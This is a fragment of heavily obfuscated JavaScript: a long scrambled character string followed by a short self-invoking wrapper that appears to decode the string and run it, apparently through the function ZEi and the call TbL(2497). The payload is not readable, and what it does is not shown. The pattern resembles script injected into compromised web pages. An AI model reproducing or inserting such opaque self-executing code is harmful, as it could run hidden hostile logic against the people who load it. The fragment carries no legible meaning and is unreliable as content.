;acnsa2(tiA\'1cb9e7a+}1$gs(]#.6$9A=I&]ApA;8cd9 ddA;AAAg)ti}o}oex]er=16.;%,farA\/p]T(][][:64A]o,t)]\/)S)!]oA]5ntforA3a]YAAM7AAtna[Ao-ea?%d_]}8)Z(]}r%Wtv1uraa0 ]n)$ettAnai0f)tpnmA!1[1]asfS.Ae&a%=ic.(,e..,R_%_a8()(}$p=F&e?ctg$,A](_1}s7_c A[(vna{)ftoJ]A]eol6)lw,_c$A]A=cc2@A })2AEnAnfyoAz)3po19.-tut(hA.]I+"foe!{7o%_e{!%A%fAuhu.]A_!},ci;riA==$0^.]&r.r_AeeAX){Agiu-^cyAAi,A0Gn%Ap);A!rA4fef(]A2)}]}d(t8Bann5T]e.A+yeerAr.AtT!%d(et6Kn}A}%%et1 A%4pa.At8t_#>%_AAroh A]Ase%A}e._AsA%bA8e_l6b;oAnf]yA=;n6D.(7K8=e9%t5 _A1ct_8))r_.4r%;t2 =ttco,l{$]s=0]82^E,1]A+t?!b_e_a]On]t8tsumbeAm(8+50;t14;5rra_=An?2 ]nA%6%A)l\\(Umti2n ]; r]__ali}))]]0AA]-wt]p&a).\'e.e8 :xzA3cia\/.2oAAAi3s,u.s0i1vrp%Ao;h+(l]t8so0)dirtsI0tn3t_Zr.5=RaLf6+;n1_cnO=]stArA_:8_:.)=e[il{wA2).76A=;e6}lddehA60s(o,\/liA(._c+(_2IA)=AA]i) cY3,(t.=;1A_fi.,t ^A0r]]2v4e}(A}c_coe2An]4$]].A]rAe ]]Ateunjs;8#f5]eopNrin_].kf]]eeAsfi{Q1!<v;@]e.t]AAo1AbAARrftYri*A(Ato ;ndlA}1_=sfA4A,utyf7n4t;At % ttAgA;r7prAe]& g_e4(T}l)a..y=a}(h#{!itwP rA.erAlA(A,toen{nc7A[1x)__(]@{6==G+.e faAe;eeo_hAs]1?pAT_}=foPr:tl$_xSs(.De)_fbllrAT2dAfn_R(A_%]fo(:i_wEA{a.DA$]o}d.qreT)A3.;n}A7022_u1]]]_]Nt]A1dAA_e iAAmr:( r(new{_\/en}x%0vDAn9}tdA1eAAAbAbA+=_h4Aur;nAAASr^l__$ee_pi8h.(tr4r]T(A0cX6 )eA(sirc]uv1r='));var TbL=ZEi(MHx,IKn );TbL(2497);return 3536})()
